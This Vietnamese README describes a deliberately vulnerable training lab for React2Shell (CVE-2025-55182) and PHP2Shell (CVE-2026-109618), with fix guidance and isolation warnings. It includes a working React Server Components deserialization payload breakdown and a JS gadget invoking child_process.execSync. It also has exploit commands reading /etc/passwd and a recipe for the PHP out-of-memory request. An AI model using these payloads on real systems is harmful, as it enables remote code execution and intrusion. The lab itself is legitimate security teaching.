# CVE Lab — DVWA-style (React2Shell + PHP2Shell)

Portal dạy học cơ chế 2 lỗ hổng **CRITICAL** đã bị khai thác thực tế, mỗi lỗ hổng
có mức **Vulnerable / Patched** để đối chiếu — kiểu DVWA.

> ⚠️ **Lab cố tình dính lỗi, CHỈ chạy local / LAN cách ly.** Không trỏ PoC ra
> Internet. Vụ khai thác ngoài phạm vi lab là vi phạm pháp luật.

| Lab | CVE | CVSS | Kiểu | Bản dính → bản vá |
|---|---|---|---|---|
| **React2Shell** | CVE-2025-55182 | 10.0 | Deserialization (Flight) → **RCE thật** | rsdw 19.1.1 → 19.1.2 |
| **PHP2Shell** | CVE-2026-109618 | 9.8 (CISA KEV) | OOM + `longjmp()` → invalid request state → **tiền đề RCE** | PHP 8.4.26 → 8.4.27 |

![Portal](docs/portal-rce-exec.png)

## Demo tấn công "thật" từ máy attacker (không dùng portal)

**Tài liệu:** [docs/DEMO-FLOW.md](docs/DEMO-FLOW.md) — quy trình 6 bước.

```powershell
# 1. Recon — check target có vulnerable không
python exploit-remote.py --target http://10.1.50.20:4001/action --check

# 2. Tấn công RCE
python exploit-remote.py --target http://10.1.50.20:4001/action `
    --cmd "cat /etc/passwd; id"

# (connection treo là expected — gadget chiếm thenable, output chỉ nằm server-side)

# 3. Verify trong Elastic
python es-query.py --kw "__PWN_BEGIN__" --since 15
python es-query.py --kw "__EXEC_CMD__" --since 15
python es-query.py --kw "Allowed memory size" --index logs-system.syslog-default

# 4. Kibana KQL
#    message: "__EXEC_CMD__" or message: "__PWN_BEGIN__"
```

Xem mục "tools" trong [docs/TOOLS-REFERENCE.md](docs/TOOLS-REFERENCE.md) — phân vai
`remote.py` / `attack.py` / `exploit-remote.py` / `es-query.py`.

## 1. Chạy nhanh

```powershell
# PowerShell
.\run.ps1

# cmd.exe / double-click
run.cmd
```

→ mở **http://localhost:8080/**

Yêu cầu: Docker Desktop đang chạy. Lần đầu build ~2–4 phút (pull image +
npm install).

### Tính năng chính

| Nút | Làm gì |
|---|---|
| **🚀 Fire PoC** | Gửi payload qua HTTP thật tới lab, hiện raw request + verdict |
| **▶ Execute / ▶ Gửi payload JS** *(React2Shell)* | Gõ lệnh shell hoặc JS payload → chạy thật trong container, stdout hiện trong terminal |
| **▶ Execute** *(React2Shell)* | Gõ lệnh vào ô `lab $` → gadget gọi `child_process.execSync()` trong container, **stdout thật hiện ngay trong ô terminal** |
| **▶ Gửi payload JS** *(React2Shell, nâng cao)* | Tự tay viết `_prefix` JS nguyên văn — mọi console.log của bạn hiện trong terminal |
| **🚀 Fire PoC (marker)** | Payload gốc in `7*7+1=50`, để đối chiếu với bản vá |
| **⚠ Vulnerable / 🛡 Patched** | Đổi phiên bản (React qua npm hot-swap, PHP đổi container) |
| **“Payload gửi lên server”** | Xem nguyên văn bytes đã gửi (`POST /action`, `POST /`) |

### Kết quả đã kiểm chứng

| Lab | Mode | Verdict | Bằng chứng |
|---|---|---|---|
| React2Shell | 19.1.1 | **VULNERABLE** | `uid=0(root)` + stdout lệnh trả về UI; client không nhận response (gadget chiếm thenable) |
| React2Shell | 19.1.2 | **PATCHED** | HTTP 200 ~5ms, không có output lệnh |
| PHP2Shell | 8.4.26 | **VULNERABLE** | HTTP 500 ~60ms, `Allowed memory size ... exhausted ... Unknown on line 0` (app chưa chạy) |
| PHP2Shell | 8.4.27 | **PATCHED** | HTTP 200 ~45ms, app chạy bình thường |

## 2. Kiến trúc

Portal hỗ trợ **hai chế độ deploy**:

### Chế độ A — Docker (mặc định, cách nhanh nhất)

```mermaid
flowchart LR
    U[Browser :8080] --> P[portal<br/>node:20-alpine]
    P -->|"POST /action + /stats /swap"| R[react2shell<br/>rsdw 19.1.1 ↔ 19.1.2]
    P -->|"multipart OOM ~19MB"| V[php2shell<br/>php:8.4.26-apache]
    P -->|"đối chiếu"| W[php2shell-patched<br/>php:8.4.27-apache]
```

Chỉ portal lộ port; 3 backend nằm trong network nội bộ compose.

### Chế độ B — Bare-metal trên host (không Docker, RCE chạm filesystem thật)

```mermaid
flowchart LR
    U[Browser :8080] --> PS[systemd cve-portal<br/>node :8080]
    PS -->|"POST /action"| RS[systemd cve-rsc<br/>node rsdw 19.1.1 :4001<br/>user www-data]
    PS -->|"multipart OOM"| AP[Apache vhost :8082]
    AP -->|"fastcgi Unix sock"| FPM[systemd php84-fpm<br/>PHP 8.4.26 upstream<br/>build from source]
```

Bare-metal để **RCE thực thi bằng user thật trên filesystem thật của host**
(`www-data`) — chứng minh đúng mô hình nạn nhân thực tế. Các bước chính
(scripts đầy đủ trong `deploy/host/`):

1. `setup-host-lab.sh` — systemd unit cho portal + RSC, docroot PHP
2. `build-php84.sh` — build PHP **8.4.26 upstream** (Ubuntu đã backport patch vào gói 8.3.x → không vulnerable được)
3. `fixfpm.sh` — FPM pool `listen.owner=www-data`, `pm.max_children=20`
4. `fixproxy2.sh` — **`ProxyPassMatch`** thay vì `SetHandler` (Apache `SetHandler proxy:fcgi` nuốt POST body → `raw_len=0`)
5. Portal gửi `Buffer` + `content-length` rõ (không chunked) — Apache mới forward 19MB body
6. Verdict PHP: **HTTP 503 + `Broken pipe sending stdin`** trong Apache log = FPM OOM-abort = vulnerable

### Cấu trúc file

```
cve-multi-lab/
├── docker-compose.yml
├── run.ps1 / run.cmd
├── portal/                    # UI DVWA + API điều phối
│   ├── server.js
│   └── public/index.html
├── labs/
│   ├── react2shell/           # CVE-2025-55182
│   │   ├── server.js          #   POST /action (Flight endpoint) + /stats
│   │   ├── Dockerfile         #   ARG REACT_VERSION 19.1.1 | 19.1.2
│   │   └── Dockerfile.prebuilt  # khi container không resolve được npm registry
│   └── php2shell/             # CVE-2026-109618
│       ├── Dockerfile         #   ARG PHP_BASE
│       ├── start.sh
│       ├── lab.ini            #   memory_limit=16M, post_max_size=1M
│       └── app/index.php      #   ghi /tmp/boot_marker.log
└── deploy/host/               # bare-metal scripts (Ubuntu 24.04 + Apache)
    ├── setup-host-lab.sh
    ├── build-php84.sh
    ├── fixfpm.sh / fixproxy2.sh
    └── smoke.sh
```

## 3. Cơ chế khai thác

### React2Shell (deserialization)

Payload multipart 5 field — phân tích từng field:

| Field | Nội dung | Vai trò |
|---|---|---|
| `0` | `"$1"` | trỏ sang chunk 1 |
| `1` | object mượn shape `Chunk` (`status`/`value`/`then`) | **fake Chunk** — `then` biến nó thành thenable để tái nhập parser |
| `2` | `"$@3"` | đưa object thô của attacker vào parser (`case "@"`) |
| `3` | `[]` | bàn đạp prototype: `[].constructor.constructor` → **`Function`** |
| `4` | `_prefix` / `_formData.get` | ghi đè field nội bộ; `get` bị tráo thành `Function` |

Điểm chết người trong 19.1.1 — đi theo path **không** kiểm `hasOwnProperty`:

```javascript
for (key = 1; key < reference.length; key++)
  parentObject = parentObject[reference[key]];   // getOutlinedModel
```

Sau đó `Function(_prefix + id)` — hàm do attacker sinh được gắn làm `then`
của object attacker, và **`await` khiến JS gọi `then()` → thân hàm chạy**.
Đây là chi tiết quan trọng: không `await` thì không nổ.

**RCE thật** — `_prefix` chỉ cần đổi thành:

```javascript
(function(){ var cp = process.mainModule.require("child_process");
  var o = cp.execSync("id", {encoding:"utf8"});
  console.log("__PWN_BEGIN__\n" + o + "__PWN_END__"); })();//
```

`process.mainModule` là lối thoát khỏi global scope (gadget không có `require`).

### PHP2Shell (OOM + longjmp)

Payload ~19 MB multipart:

| Thành phần | Vai trò |
|---|---|
| Content-Length 19 MB (`post_max_size=1M`) | vượt giới hạn nhưng vẫn đi vào parser |
| 400.000 header (`X-Pad-N:`) | chi phí RAM ~60–100MB ≫ wire 19MB → nổ `memory_limit=16M` |
| 400 empty `filename=""` | tạo metadata upload **không** tính `max_file_uploads` |
| tên field `a[k0][k1][k2][k3]` | nhân chi phí array lồng |

Chuỗi: `php_request_startup()` → OOM → `zend_bailout()`/`longjmp()` bỏ cleanup →
state nửa vời vẫn reachable → **mod_php gọi `php_request_shutdown()` vô điều kiện**
trên state đó. Kết quả quan sát: HTTP 500 + `Unknown on line 0` (app chưa chạy).

⚠️ Đây là **tiền đề RCE** — bước cuối (biến state hỏng thành điều khiển luồng)
cần heap grooming chính xác; advisory không phát hành PoC. Lab không vũ khí hoá.

## 4. API

```powershell
# Danh sách lab
curl.exe http://127.0.0.1:8080/api/labs

# Đổi mức
curl.exe -X POST -H "content-type: application/json" -d '{\"mode\":\"patched\"}' `
  http://127.0.0.1:8080/api/labs/react2shell/mode

# Fire PoC (marker)
curl.exe -X POST http://127.0.0.1:8080/api/labs/react2shell/fire

# RCE thật
curl.exe -X POST -H "content-type: application/json" `
  -d '{\"mode\":\"exec\",\"cmd\":\"id; ls /app\"}' `
  http://127.0.0.1:8080/api/labs/react2shell/fire
```

`verdict`: `VULNERABLE` | `PATCHED` | `NOT_TRIGGERED` | `ERROR`.

## 5. Cách fix (áp dụng cho hệ thống thật)

### React2Shell — CVE-2025-55182
- `react` + `react-server-dom-webpack/-turbopack/-parcel` → **19.0.1 / 19.1.2 / 19.2.1**+
- Next.js: `14.2.35 / 15.0.8 / 15.1.12 / 15.2.9 / 15.3.9 / 15.4.11 / 15.5.10 / 16.0.11 / 16.1.5`
  (Next vendor React riêng → `npm audit` không báo; check bằng
  `node -e "console.log(require('next/package.json').version)"`)

### PHP2Shell — CVE-2026-109618
- Nâng PHP **8.2.35 / 8.3.36 / 8.4.27 / 8.5.12**+ — biện pháp **duy nhất đầy đủ**
- Vá kèm **GHSA-6wmf-4rv5-p3rp** (stale worker state)
- Tạm thời: `memory_limit=-1` ở admin + restart mọi worker; `post_max_size` nhỏ +
  frontend chặn decoded size; giảm `max_input_nesting_level`; chặn multipart nếu
  không dùng; **không** dùng `RLIMIT_AS`/`RLIMIT_DATA`; rà `.htaccess`/`php_value`

## 6. Vận hành

```powershell
.\run.ps1              # up + mở browser
.\run.ps1 -Rebuild     # build lại toàn bộ
.\run.ps1 -Logs        # log portal
.\run.ps1 -Down        # tắt + xoá container/network
.\run.ps1 -Port 9090   # đổi port
```

Xem [HƯỚNG-DẪN-SỬ-DỤNG.md](HƯỚNG-DẪN-SỬ-DỤNG.md) — quy trình học từng lab,
troubleshooting, cách đọc proof.

## 7. Tài liệu gốc

- React advisory (03/12/2025): https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components
- PoC gốc React2Shell: https://github.com/lachlan2k/React2Shell-CVE-2025-55182-original-poc
- GHSA-w8hw-w9fx-j79w (PHP2Shell): https://github.com/php/php-src/security/advisories/GHSA-w8hw-w9fx-j79w
- GHSA-6wmf-4rv5-p3rp (stale state): https://github.com/php/php-src/security/advisories/GHSA-6wmf-4rv5-p3rp
- NVD: CVE-2025-55182 · CVE-2026-109618

## 8. An toàn & giấy phép

- Lab **vulnerable-on-purpose** cho mục đích học trong môi trường cách ly.
- RCE mode chỉ chạy trong container Alpine tối giản, không mount volume nhạy cảm.
- Đừng deploy lab ra Internet; đừng trỏ PoC vào hệ thống không thuộc quyền kiểm thử của bạn.
- Việt Nam: Luật An ninh mạng 2018, Nghị định 15/2020/NĐ-CP, BLHS Điều 285–287.
